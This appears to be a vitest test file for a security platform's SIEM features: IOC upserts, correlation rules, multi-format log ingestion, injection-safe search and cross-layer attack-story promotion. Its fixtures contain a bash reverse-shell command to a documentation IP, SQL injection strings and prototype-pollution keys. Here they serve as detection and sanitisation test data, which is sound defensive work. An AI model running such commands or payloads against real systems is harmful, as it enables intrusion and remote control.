import {
  BUILTIN_SIEM_RULES,
  siemCorrelationRuleRecordSchema,
  siemEventRecordSchema,
  siemIocRecordSchema,
  untrusted,
  untrustedTextSchema,
} from '@panoptes/core';
import { withRuntimeTestDb } from '@panoptes/db';
import { describe, expect, it } from 'vitest';
import { z } from 'zod';
import { edrCapabilities } from './edr.js';
import { exposedOverMcp } from './define.js';
import { mcpTools, registry } from './index.js';
import { invokeWith } from './invoke.js';
import {
  sanitizeSiemJsonObject,
  siemCapabilities,
  siemIngestOutputSchema,
  siemRuleViewSchema,
  siemStoryPromote,
} from './siem.js';
import { NOW, auditRows, ctxFor, expectCode, insertAccount, tokenActor } from './test-support.js';

function toReferenceOutputSchema(schema: z.ZodType) {
  return z.toJSONSchema(schema, {
    io: 'output',
    unrepresentable({ zodSchema }) {
      if (zodSchema instanceof z.ZodDate) return { type: 'string', format: 'date-time' };
      return 'throw';
    },
  });
}

describe('SIEM capabilities', () => {
  it('passes reference JSON schema serialization and hygiene rules for all SIEM capabilities', () => {
    for (const cap of siemCapabilities) {
      const inputJson = JSON.stringify(z.toJSONSchema(cap.input, { io: 'input' }));
      const outputJson = JSON.stringify(toReferenceOutputSchema(cap.output));
      const combined = `${cap.name}\n${cap.title}\n${cap.description}\n${inputJson}\n${outputJson}`;

      expect(
        /"(?:handler|auditOk|_zod|token_hash|session_hash|examples?)"\s*:/.test(combined)
      ).toBe(false);
      expect(
        /\/(?:Users|home|private|tmp)\/|[A-Za-z]:\\\\|127\.0\.0\.1|localhost/.test(combined)
      ).toBe(false);
      expect(/[\w.-]+@[\w.-]+\.[a-z]+/i.test(combined)).toBe(false);
    }

    expect(siemCapabilities.map((c) => c.name)).toEqual([
      'siem.ingest',
      'siem.search',
      'siem.stats',
      'siem.iocs_list',
      'siem.ioc_upsert',
      'siem.ioc_revoke',
      'siem.rules_list',
      'siem.rule_save',
      'siem.attack_stories',
      'siem.story_promote',
    ]);
    expect(exposedOverMcp(siemStoryPromote)).toBe(true);
    expect(registry).toContain(siemStoryPromote);
    expect(mcpTools.get('siem_story_promote')).toBe(siemStoryPromote);
  });

  it('manages IOCs and declarative correlation rules with validation and role boundaries', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminCtx = ctxFor(
        db,
        { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
        NOW
      );
      const triageCtx = ctxFor(
        db,
        tokenActor('00000000-0000-4000-8000-000000000031', ['read', 'triage']),
        NOW
      );
      const readCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000032', ['read']), NOW);

      // Invalid IP IOC fails cleanly with invalid_input.
      await expectCode(
        invokeWith(siemCapabilities, triageCtx, 'siem.ioc_upsert', {
          ioc_type: 'ip',
          ioc_value: 'not-an-ip-address',
          severity: 'high',
        }),
        'invalid_input'
      );

      // Valid IP and CIDR IOCs upsert cleanly.
      const ioc1 = siemIocRecordSchema.parse(
        await invokeWith(siemCapabilities, triageCtx, 'siem.ioc_upsert', {
          ioc_type: 'ip',
          ioc_value: '203.0.113.42',
          severity: 'critical',
          confidence: 95,
          source: 'northwind-threat-feed',
          description: 'Known credential stuffing source',
          tags: ['botnet', 'edge'],
        })
      );
      expect(ioc1.ioc_value).toEqual(untrusted('203.0.113.42'));
      expect(ioc1.active).toBe(true);

      const ioc2 = siemIocRecordSchema.parse(
        await invokeWith(siemCapabilities, triageCtx, 'siem.ioc_upsert', {
          ioc_type: 'cidr',
          ioc_value: '198.51.100.17/24',
          severity: 'high',
          confidence: 80,
          source: 'northwind-threat-feed',
        })
      );
      expect(ioc2.ioc_value).toEqual(untrusted('198.51.100.0/24'));

      const listed = z
        .object({ items: z.array(siemIocRecordSchema), active_count: z.int() })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.iocs_list', {}));
      expect(listed.active_count).toBe(2);
      expect(listed.items).toHaveLength(2);

      // Revoking an IOC deactivates it without deleting audit state.
      const revoked = z
        .object({ id: z.guid(), active: z.boolean() })
        .parse(await invokeWith(siemCapabilities, triageCtx, 'siem.ioc_revoke', { id: ioc2.id }));
      expect(revoked.active).toBe(false);

      const afterRevoke = z
        .object({ items: z.array(siemIocRecordSchema), active_count: z.int() })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.iocs_list', { active_only: true })
        );
      expect(afterRevoke.active_count).toBe(1);
      expect(afterRevoke.items).toHaveLength(1);

      // Non-admin cannot save custom correlation rules.
      await expectCode(
        invokeWith(siemCapabilities, triageCtx, 'siem.rule_save', {
          rule_key: 'custom:admin_probe',
          title: 'Sensitive admin path probe',
          description: 'Detects blocked probes to internal admin paths.',
          severity: 'high',
          enabled: true,
          mitre_techniques: ['T1595'],
          definition: {
            mode: 'single',
            where: [{ field: 'http_path', prefix: '/internal-admin' }],
          },
        }),
        'forbidden'
      );

      // Reject prototype-chain keys in siem.rule_save rule fields.
      for (const badField of ['attrs.__proto__', 'attrs.constructor', 'attrs.prototype']) {
        await expectCode(
          invokeWith(siemCapabilities, adminCtx, 'siem.rule_save', {
            rule_key: 'custom:proto_reject',
            title: 'Proto field test',
            description: 'Must be rejected by rule schema.',
            severity: 'low',
            enabled: true,
            mitre_techniques: [],
            definition: {
              mode: 'single',
              where: [{ field: badField, exists: true }],
            },
          }),
          'invalid_input'
        );
      }

      // Admin saves a custom zero-regex correlation rule.
      const savedRule = siemCorrelationRuleRecordSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.rule_save', {
          rule_key: 'custom:admin_probe',
          title: 'Sensitive admin path probe',
          description: 'Detects blocked probes to internal admin paths.',
          severity: 'high',
          enabled: true,
          mitre_techniques: ['T1595'],
          definition: {
            mode: 'single',
            where: [{ field: 'http_path', prefix: '/internal-admin' }],
          },
        })
      );
      expect(savedRule.rule_key).toBe('custom:admin_probe');
      expect(savedRule.builtin).toBe(false);

      const rules = z
        .object({
          items: z.array(siemRuleViewSchema),
          builtin_count: z.int(),
          custom_count: z.int(),
          enabled_count: z.int(),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.rules_list', {}));
      expect(rules.builtin_count).toBe(BUILTIN_SIEM_RULES.length);
      expect(rules.custom_count).toBe(1);
      expect(rules.items.some((r) => r.rule_key === 'custom:admin_probe')).toBe(true);
    }));

  it('ingests multi-format SIEM logs, updates rollups atomically, matches IOCs and rules, searches with partition pruning, and correlates cross-layer attack stories', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminCtx = ctxFor(
        db,
        { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
        NOW
      );
      const readCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000041', ['read']), NOW);

      // Seed an IOC and a custom rule.
      await invokeWith(siemCapabilities, adminCtx, 'siem.ioc_upsert', {
        ioc_type: 'ip',
        ioc_value: '203.0.113.99',
        severity: 'critical',
        confidence: 98,
        source: 'northwind-feed',
      });
      await invokeWith(siemCapabilities, adminCtx, 'siem.rule_save', {
        rule_key: 'custom:waf_sqli_block',
        title: 'WAF SQLi block rule hit',
        description: 'Fires when WAF blocks a SQL injection request.',
        severity: 'high',
        enabled: true,
        mitre_techniques: ['T1190'],
        definition: {
          mode: 'single',
          where: [
            { field: 'source_type', equals: 'waf_http' },
            { field: 'waf_rule_id', equals: 'waf-sqli-101' },
          ],
        },
      });

      const t1 = new Date(NOW.getTime() - 180_000).toISOString();
      const t2 = new Date(NOW.getTime() - 120_000).toISOString();
      const wafRecord = {
        RayID: 'ray-987654321',
        EdgeStartTimestamp: t1,
        ClientIP: '203.0.113.99',
        ClientRequestHost: 'api-edge-01.example.com',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/orders?id=1%20UNION%20SELECT%201',
        EdgeResponseStatus: 403,
        FirewallMatchesActions: ['block'],
        FirewallMatchesRuleIDs: ['waf-sqli-101'],
        ClientRequestUserAgent: 'sqlmap/1.8',
      };
      const cloudAuditRecord = {
        eventTime: t2,
        eventSource: 'iam.amazonaws.com',
        eventName: 'CreateAccessKey',
        awsRegion: 'us-east-1',
        sourceIPAddress: '203.0.113.99',
        userIdentity: { arn: 'arn:aws:iam::111122223333:user/compromised-svc' },
        requestParameters: { userName: 'northwind-deploy' },
      };

      const ingestRes = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'auto',
          source_name: 'edge-waf',
          records: [wafRecord, cloudAuditRecord, 'not a valid log format line'],
        })
      );

      expect(ingestRes.received).toBe(3);
      expect(ingestRes.accepted).toBe(2);
      expect(ingestRes.inserted).toBe(2);
      expect(ingestRes.duplicates).toBe(0);
      expect(ingestRes.rejected).toBe(1);
      expect(ingestRes.ioc_hits).toBeGreaterThanOrEqual(2);
      expect(ingestRes.rule_hits).toBeGreaterThanOrEqual(1);

      // Re-ingesting the same records is idempotent and does not double-count rollups.
      const dupRes = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'auto',
          source_name: 'edge-waf',
          records: [wafRecord, cloudAuditRecord],
        })
      );
      expect(dupRes.inserted).toBe(0);
      expect(dupRes.duplicates).toBe(2);

      // Search with filters and untrusted projection.
      const searchRes = z
        .object({
          items: z.array(siemEventRecordSchema),
          total_in_window: z.int(),
          query_clauses_applied: z.int(),
          query_errors: z.array(z.string()),
        })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.search', {
            source_type: 'waf_http',
            waf_rule_id: 'waf-sqli-101',
            src_ip: '203.0.113.99',
          })
        );
      expect(searchRes.total_in_window).toBe(1);
      expect(searchRes.items).toHaveLength(1);
      expect(searchRes.query_clauses_applied).toBe(0);
      expect(searchRes.query_errors).toEqual([]);
      expect(searchRes.items[0]?.host).toEqual(untrusted('api-edge-01.example.com'));
      expect(searchRes.items[0]?.waf_rule_id).toEqual(untrusted('waf-sqli-101'));

      // Ingest dns_query and scm_audit records and test safe structured query AST execution.
      const dnsRecord = {
        timestamp: new Date(NOW.getTime() - 60_000).toISOString(),
        qname: 'a7f9c2e8b4d1098a7f9c2e8b4d1098a7f9c2e8b4d1098.tunnel.example.com',
        qtype: 'TXT',
        rcode: 'NOERROR',
        client_ip: '198.51.100.44',
        resolver: 'dns-edge-01.example.com',
      };
      const scmRecord = {
        '@timestamp': new Date(NOW.getTime() - 45_000).toISOString(),
        action: 'protected_branch.destroy',
        actor: 'compromised-maintainer',
        org: 'northwind',
        repo: 'northwind/ledger-api',
        actor_ip: '198.51.100.55',
      };
      const extraIngest = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'auto',
          source_name: 'corp-dns-scm',
          records: [dnsRecord, scmRecord],
        })
      );
      expect(extraIngest.inserted).toBe(2);

      // Structured query: CIDR + source + prefix wildcard + negation over NULLable columns.
      const qWaf = z
        .object({
          items: z.array(siemEventRecordSchema),
          total_in_window: z.int(),
          query_clauses_applied: z.int(),
          query_errors: z.array(z.string()),
        })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.search', {
            query: 'source:waf_http AND ip:203.0.113.0/24 AND path:/api/v1/* -outcome:success',
          })
        );
      expect(qWaf.query_errors).toEqual([]);
      expect(qWaf.query_clauses_applied).toBe(4);
      expect(qWaf.total_in_window).toBe(1);

      // Negation on nullable waf_action must keep non-WAF dns_query and scm_audit rows!
      const qDns = z
        .object({
          items: z.array(siemEventRecordSchema),
          total_in_window: z.int(),
          query_clauses_applied: z.int(),
          query_errors: z.array(z.string()),
        })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.search', {
            query: 'source:dns_query -waf_action:allow',
          })
        );
      expect(qDns.query_errors).toEqual([]);
      expect(qDns.query_clauses_applied).toBe(2);
      expect(qDns.total_in_window).toBe(1);

      const qScm = z
        .object({
          items: z.array(siemEventRecordSchema),
          total_in_window: z.int(),
          query_clauses_applied: z.int(),
          query_errors: z.array(z.string()),
        })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.search', {
            query: 'source:scm_audit AND actor:compromised-*',
          })
        );
      expect(qScm.query_errors).toEqual([]);
      expect(qScm.total_in_window).toBe(1);

      // Wildcard metacharacters (%) and SQL injection strings are strictly parameterized and never leak rows.
      const qInjection = z
        .object({
          items: z.array(siemEventRecordSchema),
          total_in_window: z.int(),
          query_clauses_applied: z.int(),
          query_errors: z.array(z.string()),
        })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.search', {
            query: 'host:"\' OR 1=1--" AND path:/%_*',
          })
        );
      expect(qInjection.query_errors).toEqual([]);
      expect(qInjection.total_in_window).toBe(0);

      // Invalid structured query surfaces query_errors cleanly without leaking unfiltered events.
      const qBad = z
        .object({
          items: z.array(siemEventRecordSchema),
          total_in_window: z.int(),
          query_clauses_applied: z.int(),
          query_errors: z.array(z.string()),
        })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.search', {
            query: 'badfield:foo OR severity:critical',
          })
        );
      expect(qBad.items).toEqual([]);
      expect(qBad.total_in_window).toBe(0);
      expect(qBad.query_clauses_applied).toBe(0);
      expect(qBad.query_errors.length).toBeGreaterThanOrEqual(2);

      // Verify stats rollups and partition counts.
      const stats = z
        .object({
          hours: z.int(),
          total_events: z.string(),
          error_events: z.string(),
          blocked_events: z.string(),
          high_crit_events: z.string(),
          avg_eps: z.number(),
          by_source: z.array(
            z.object({
              source_type: z.string(),
              source_name: untrustedTextSchema,
              event_count: z.string(),
              blocked_count: z.string(),
              high_crit_count: z.string(),
            })
          ),
          hourly: z.array(
            z.object({
              bucket_start: z.date(),
              event_count: z.string(),
              error_count: z.string(),
              blocked_count: z.string(),
              high_crit_count: z.string(),
            })
          ),
          siem_partition_count: z.int(),
          edr_partition_count: z.int(),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.stats', { hours: 24 }));

      expect(stats.total_events).toBe('4');
      expect(stats.blocked_events).toBe('1');
      expect(stats.siem_partition_count).toBeGreaterThanOrEqual(2);
      expect(stats.edr_partition_count).toBeGreaterThanOrEqual(2);
      expect(stats.by_source.length).toBeGreaterThanOrEqual(4);

      // Ingest a matching eBPF EDR shell-spawn detection on the exact same host to trigger a cross-layer attack story.
      await invokeWith(edrCapabilities, adminCtx, 'edr.ingest', {
        producer: 'panoptes_ebpf',
        events: [
          {
            producer: 'panoptes_ebpf',
            event_kind: 'process_exec',
            host: 'api-edge-01.example.com',
            observed_at: new Date(NOW.getTime() - 90_000).toISOString(),
            pid: 500,
            ppid: 1,
            uid: 1000,
            gid: 1000,
            comm: 'nginx',
            exe: '/usr/sbin/nginx',
          },
          {
            producer: 'panoptes_ebpf',
            event_kind: 'process_exec',
            host: 'api-edge-01.example.com',
            observed_at: new Date(NOW.getTime() - 30_000).toISOString(),
            pid: 510,
            ppid: 500,
            uid: 1000,
            gid: 1000,
            comm: 'bash',
            exe: '/bin/bash',
            cmdline: 'bash -i >& /dev/tcp/203.0.113.99/4444 0>&1',
          },
        ],
      });

      const storiesRes = z
        .object({
          stories: z.array(
            z.object({
              story_id: z.string(),
              title: untrustedTextSchema,
              severity: z.string(),
              confidence: z.number(),
              shared_entities: z.array(untrustedTextSchema),
              layers: z.array(z.string()),
              mitre_techniques: z.array(z.string()),
              summary: untrustedTextSchema,
              timeline: z.array(
                z.object({
                  at: z.string(),
                  layer: z.string(),
                  title: untrustedTextSchema,
                  severity: z.string(),
                })
              ),
              temporary_mitigation_guidance: z.string(),
              root_cause_remediation_guidance: z.string(),
            })
          ),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.attack_stories', { hours: 24 }));

      expect(storiesRes.stories.length).toBeGreaterThanOrEqual(1);
      const crossLayer = storiesRes.stories.find(
        (s) => s.layers.includes('waf_siem') && s.layers.includes('ebpf_edr')
      );
      expect(crossLayer).toBeDefined();
      expect(crossLayer?.severity).toBe('critical');
      expect(crossLayer?.temporary_mitigation_guidance).toContain('temporary perimeter mitigation');
      expect(crossLayer?.root_cause_remediation_guidance.length).toBeGreaterThan(20);

      // Seed a matching unassigned behavioral insight sharing the same host pivot.
      const [insightRow] = await db<{ id: string }[]>`
        insert into public.behavioral_insights (
          fingerprint, source, subject_kind, subject_id, pattern_class, severity, status,
          anomaly_score, ml_confidence, autoencoder_error, title, summary, evidence,
          model_version, first_seen_at, last_seen_at
        )
        values (
          'beh-story-link-1', 'edge-waf', 'network', '203.0.113.0/24', 'waf_evasion_origin_probe',
          'high', 'open', 86, 0.93, 1.4, 'WAF evasion probe on api-edge-01.example.com',
          'Repeated SQLi probes followed by shell spawn on api-edge-01.example.com',
          ${db.json({ host: 'api-edge-01.example.com', src_ip: '203.0.113.99' })},
          'panoptes-behavioral-v2.0.0',
          ${new Date(NOW.getTime() - 120_000)}, ${new Date(NOW.getTime() - 20_000)}
        )
        returning id`;

      // Read-only actor cannot promote attack stories.
      await expectCode(
        invokeWith(siemCapabilities, readCtx, 'siem.story_promote', {
          pivot_key: 'host:api-edge-01.example.com',
        }),
        'forbidden'
      );

      // Missing story pivot returns clean 404 not_found.
      await expectCode(
        invokeWith(siemCapabilities, adminCtx, 'siem.story_promote', {
          pivot_key: 'host:nonexistent-node.example.com',
        }),
        'not_found'
      );

      // Promote matching story to case, linking EDR detection + behavioral insight and writing audit_log!
      const promoted = siemStoryPromote.output.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.story_promote', {
          pivot_key: 'host:api-edge-01.example.com',
          hours: 24,
          note: 'Escalated from SIEM cross-layer attack story.',
        })
      );
      expect(promoted.pivot_key).toBe('host:api-edge-01.example.com');
      expect(promoted.title.untrusted).toBe(true);
      expect(promoted.severity).toBe('critical');
      expect(promoted.linked_edr_count).toBeGreaterThanOrEqual(1);
      expect(promoted.linked_insight_count).toBe(1);

      const [linkedInsight] = await db<{ case_id: string | null; status: string }[]>`
        select case_id, status from public.behavioral_insights where id = ${insightRow!.id}::uuid`;
      expect(linkedInsight).toEqual({
        case_id: promoted.case_id,
        status: 'promoted_to_case',
      });

      const linkedEdrRows = await db<{ case_id: string | null }[]>`
        select case_id from public.edr_detections where hostname = 'api-edge-01.example.com'`;
      expect(linkedEdrRows.every((r) => r.case_id === promoted.case_id)).toBe(true);

      const [caseNote] = await db<{ body: string }[]>`
        select body from public.case_notes where case_id = ${promoted.case_id}::uuid`;
      expect(caseNote?.body).toContain('Temporary mitigation reminder');
      expect(caseNote?.body).toContain('Escalated from SIEM cross-layer attack story.');

      const audits = await auditRows(db);
      expect(audits.some((a) => a.capability === 'siem.story_promote' && a.outcome === 'ok')).toBe(
        true
      );
    }));

  it('strips __proto__, constructor, and prototype keys in sanitizeSiemJsonObject without prototype pollution', () => {
    const hostile = JSON.parse(
      '{"__proto__":{"polluted":true},"constructor":{"bad":1},"prototype":{"bad":2},"__pro\\u0000to__":{"Sneaky":1},"nested":{"__proto__":{"deep":true},"ok":"yes"},"safe":"value"}'
    ) as Record<string, unknown>;
    const cleaned = sanitizeSiemJsonObject(hostile);
    expect(Object.getPrototypeOf(cleaned)).toBe(Object.prototype);
    expect(Object.keys(cleaned)).toEqual(['nested', 'safe']);
    expect(cleaned.safe).toBe('value');
    expect(Object.keys(cleaned.nested as Record<string, unknown>)).toEqual(['ok']);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(({} as Record<string, unknown>).deep).toBeUndefined();
  });
});
